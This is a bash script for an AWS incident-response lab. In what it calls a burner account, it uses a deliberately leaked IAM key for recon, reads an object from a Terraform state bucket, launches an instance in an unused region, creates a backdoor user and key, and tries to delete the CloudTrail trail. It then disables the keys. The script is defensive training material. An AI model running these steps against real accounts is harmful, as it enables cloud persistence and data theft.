#!/usr/bin/env bash
# =============================================================================
# Leaked-credential ATTACK SIMULATION for the IR-agent lab.  BURNER ACCOUNT ONLY.
#
# Creates a throwaway IAM user (`deploy-bot`) + an access key (the "leaked"
# credential), then performs attacker-like actions USING THAT KEY:
#   - recon (GetCallerIdentity, DescribeRegions, ListUsers, ListBuckets)
#   - S3 data disclosure (ListObjects + GetObject on the Terraform state bucket)
#   - resource creation in an UNUSED region (KeyPair, SecurityGroup, RunInstances)
#   - persistence (CreateUser + CreateAccessKey for a backdoor user)
#   - AccessDenied attempts (actions the key is NOT granted)
# Every action is logged with a UTC timestamp to investigation/sim-logs/.
#
# At the end it DISABLES the leaked key AND the backdoor key (Inactive) so NO
# usable long-lived credential is left behind. Created resources are LEFT as
# inactive artifacts for the IR agent to discover and remediate.
#
# It does NOT run automatically: you must type `simulate` at the prompt.
# Run it only AFTER the ir-trail CloudTrail is applied and warm (~5-15 min),
# or the S3 data-disclosure event will not be captured (data events are not
# retroactive).
# =============================================================================
set -uo pipefail   # intentionally NOT -e: some attacker calls fail on purpose

# ---- config ----
ACCOUNT="780233962660"
HOME_REGION="us-east-1"
ATTACK_REGION="ap-southeast-2"                       # deliberately unused region
STATE_BUCKET="retail-devsecops-tfstate-${ACCOUNT}"
SIM_USER="deploy-bot"                                # the "leaked" identity
BACKDOOR_USER="backdoor-admin-sim"                   # persistence artifact
AMI_PARAM="/aws/service/ami-amazon-linux-latest/al2023-ami-kernel-default-x86_64"

TS="$(date -u +%Y%m%dT%H%M%SZ)"
LOGDIR="$(cd "$(dirname "$0")" && pwd)/sim-logs"
LOG="${LOGDIR}/sim-${TS}.md"
mkdir -p "$LOGDIR"

log() {  # $1=action  $2=region/target  $3=result
  printf '| %s | %s | %s | %s |\n' "$(date -u +'%Y-%m-%d %H:%M:%S')" "$1" "$2" "$3" >> "$LOG"
}

# ---- safety banner + explicit confirmation ----
cat <<BANNER
============================================================================
 LEAKED-KEY ATTACK SIMULATION  (burner account ${ACCOUNT})
 Creates: IAM user ${SIM_USER} + leaked key, a t3.micro EC2 in ${ATTACK_REGION},
          a backdoor IAM user, a key pair and a security group; reads an object
          from ${STATE_BUCKET}.
 At the end: DISABLES the leaked key and the backdoor key (no active long-lived
          creds remain). Created resources are LEFT for the IR agent to remediate.
 Prereq:  the ir-trail CloudTrail must be applied and warm, or the S3
          data-disclosure event will not be captured.
============================================================================
BANNER
read -r -p "Type 'simulate' to proceed: " CONFIRM
[ "$CONFIRM" = "simulate" ] || { echo "Aborted."; exit 1; }

printf '# Simulation log (%s, UTC)\n\n' "$TS" > "$LOG"
printf '| Time (UTC) | Action | Region/Target | Result |\n|---|---|---|---|\n' >> "$LOG"

# =============================================================================
# PHASE 0 - setup (uses your current/admin credentials)
# =============================================================================
echo "[setup] creating ${SIM_USER} ..."
aws iam create-user --user-name "$SIM_USER" \
  --tags Key=Simulation,Value=true Key=Purpose,Value=ir-lab >/dev/null 2>&1 || true

# Remove any pre-existing access keys (idempotent re-runs: max 2 keys/user)
for k in $(aws iam list-access-keys --user-name "$SIM_USER" \
            --query 'AccessKeyMetadata[].AccessKeyId' --output text 2>/dev/null); do
  aws iam delete-access-key --user-name "$SIM_USER" --access-key-id "$k" >/dev/null 2>&1 || true
done

# Broad-but-not-unlimited policy: enough to act, missing enough to trigger AccessDenied.
cat > /tmp/deploybot-policy.json <<POL
{ "Version": "2012-10-17", "Statement": [
  { "Effect": "Allow",
    "Action": ["ec2:*","sts:GetCallerIdentity","iam:CreateUser","iam:CreateAccessKey",
               "iam:ListUsers","ssm:GetParameters"],
    "Resource": "*" },
  { "Effect": "Allow",
    "Action": ["s3:GetObject","s3:ListBucket"],
    "Resource": ["arn:aws:s3:::${STATE_BUCKET}","arn:aws:s3:::${STATE_BUCKET}/*"] },
  { "Effect": "Allow", "Action": ["s3:ListAllMyBuckets"], "Resource": "*" }
]}
POL
aws iam put-user-policy --user-name "$SIM_USER" \
  --policy-name deploybot-broad --policy-document file:///tmp/deploybot-policy.json

# Resolve an AMI for the attack region (admin).
AMI="$(aws ssm get-parameters --region "$ATTACK_REGION" --names "$AMI_PARAM" \
        --query 'Parameters[0].Value' --output text 2>/dev/null)"

# Create the "leaked" access key.
KEY_JSON="$(aws iam create-access-key --user-name "$SIM_USER" --output json)"
AKID="$(printf '%s' "$KEY_JSON" | python3 -c 'import sys,json;print(json.load(sys.stdin)["AccessKey"]["AccessKeyId"])')"
SECRET="$(printf '%s' "$KEY_JSON" | python3 -c 'import sys,json;print(json.load(sys.stdin)["AccessKey"]["SecretAccessKey"])')"
echo "[setup] leaked key id: ${AKID}"
log "SETUP created ${SIM_USER} + leaked access key ${AKID}" "$HOME_REGION" "ok"
echo "[setup] waiting 15s for key propagation ..."; sleep 15

# =============================================================================
# PHASE 1 - attacker acts USING THE LEAKED KEY ONLY (never admin creds)
# =============================================================================
# Overrides all three env vars inline so the call uses the leaked long-term key,
# not your admin session. The secret is never printed or logged.
attack() {  # $1=desc  $2=region  $3...=aws args
  local desc="$1" region="$2"; shift 2
  local out rc
  out="$(AWS_ACCESS_KEY_ID="$AKID" AWS_SECRET_ACCESS_KEY="$SECRET" AWS_SESSION_TOKEN="" \
         aws "$@" --region "$region" 2>&1)"; rc=$?
  if [ $rc -eq 0 ]; then
    log "$desc" "$region" "ok"
  elif printf '%s' "$out" | grep -qiE 'AccessDenied|not authorized|UnauthorizedOperation'; then
    log "$desc" "$region" "AccessDenied"
  else
    log "$desc" "$region" "error: $(printf '%s' "$out" | tr '\n' ' ' | cut -c1-100)"
  fi
  printf '%s' "$out"
}

echo "[attack] recon ..."
attack "recon GetCallerIdentity" "$HOME_REGION" sts get-caller-identity >/dev/null
attack "recon DescribeRegions"   "$HOME_REGION" ec2 describe-regions >/dev/null
attack "recon ListUsers"         "$HOME_REGION" iam list-users >/dev/null
attack "recon ListBuckets"       "$HOME_REGION" s3api list-buckets >/dev/null

echo "[attack] S3 data disclosure on ${STATE_BUCKET} ..."
attack "disclosure ListObjects ${STATE_BUCKET}" "$HOME_REGION" \
  s3api list-objects-v2 --bucket "$STATE_BUCKET" --max-items 20 >/dev/null
OBJKEY="$(AWS_ACCESS_KEY_ID="$AKID" AWS_SECRET_ACCESS_KEY="$SECRET" AWS_SESSION_TOKEN="" \
          aws s3api list-objects-v2 --bucket "$STATE_BUCKET" \
          --query 'Contents[0].Key' --output text --region "$HOME_REGION" 2>/dev/null)"
if [ -n "$OBJKEY" ] && [ "$OBJKEY" != "None" ]; then
  attack "disclosure GetObject ${OBJKEY}" "$HOME_REGION" \
    s3api get-object --bucket "$STATE_BUCKET" --key "$OBJKEY" /tmp/exfil.bin >/dev/null
fi

echo "[attack] resource creation in ${ATTACK_REGION} ..."
attack "create KeyPair"        "$ATTACK_REGION" ec2 create-key-pair --key-name sim-attacker-key >/dev/null
attack "create SecurityGroup"  "$ATTACK_REGION" ec2 create-security-group --group-name sim-attacker-sg --description "ir-sim" >/dev/null
if [ -n "$AMI" ] && [ "$AMI" != "None" ]; then
  attack "create RunInstances t3.micro" "$ATTACK_REGION" \
    ec2 run-instances --image-id "$AMI" --instance-type t3.micro --count 1 \
    --tag-specifications 'ResourceType=instance,Tags=[{Key=Simulation,Value=true}]' >/dev/null
else
  log "create RunInstances" "$ATTACK_REGION" "skipped: no AMI resolved"
fi

echo "[attack] persistence ..."
attack "persistence CreateUser ${BACKDOOR_USER}" "$HOME_REGION" iam create-user --user-name "$BACKDOOR_USER" >/dev/null
BK_JSON="$(attack "persistence CreateAccessKey ${BACKDOOR_USER}" "$HOME_REGION" iam create-access-key --user-name "$BACKDOOR_USER")"
BK_AKID="$(printf '%s' "$BK_JSON" | python3 -c 'import sys,json
try: print(json.load(sys.stdin)["AccessKey"]["AccessKeyId"])
except Exception: print("")' 2>/dev/null)"

echo "[attack] denied attempts (expected AccessDenied) ..."
attack "denied AttachUserPolicy AdministratorAccess" "$HOME_REGION" \
  iam attach-user-policy --user-name "$BACKDOOR_USER" --policy-arn arn:aws:iam::aws:policy/AdministratorAccess >/dev/null
attack "denied DeleteTrail ir-trail" "$HOME_REGION" cloudtrail delete-trail --name ir-trail >/dev/null
attack "denied CreateRole sim-escalate" "$HOME_REGION" \
  iam create-role --role-name sim-escalate --assume-role-policy-document '{"Version":"2012-10-17","Statement":[]}' >/dev/null

# =============================================================================
# PHASE 2 - CREDENTIAL teardown (your explicit requirement)
# =============================================================================
echo "[teardown] disabling leaked + backdoor keys ..."
aws iam update-access-key --user-name "$SIM_USER" --access-key-id "$AKID" --status Inactive >/dev/null 2>&1 \
  && log "CONTAINMENT leaked key ${AKID} set INACTIVE" "$HOME_REGION" "ok"
if [ -n "${BK_AKID:-}" ]; then
  aws iam update-access-key --user-name "$BACKDOOR_USER" --access-key-id "$BK_AKID" --status Inactive >/dev/null 2>&1 \
    && log "CONTAINMENT backdoor key ${BK_AKID} set INACTIVE" "$HOME_REGION" "ok"
fi

# Scrub local secrets/files
unset SECRET KEY_JSON BK_JSON
rm -f /tmp/exfil.bin /tmp/deploybot-policy.json

echo
echo "Done. Leaked key ${AKID} is INACTIVE. Simulation log: ${LOG}"
echo "LEFT FOR THE IR AGENT TO REMEDIATE:"
echo "  - EC2 instance + key pair + security group in ${ATTACK_REGION}"
echo "  - backdoor IAM user ${BACKDOOR_USER} (its key is inactive)"
echo "  - IAM user ${SIM_USER} (its leaked key is inactive)"
echo "First/last attacker action timestamps are in the log for your MTTD math."
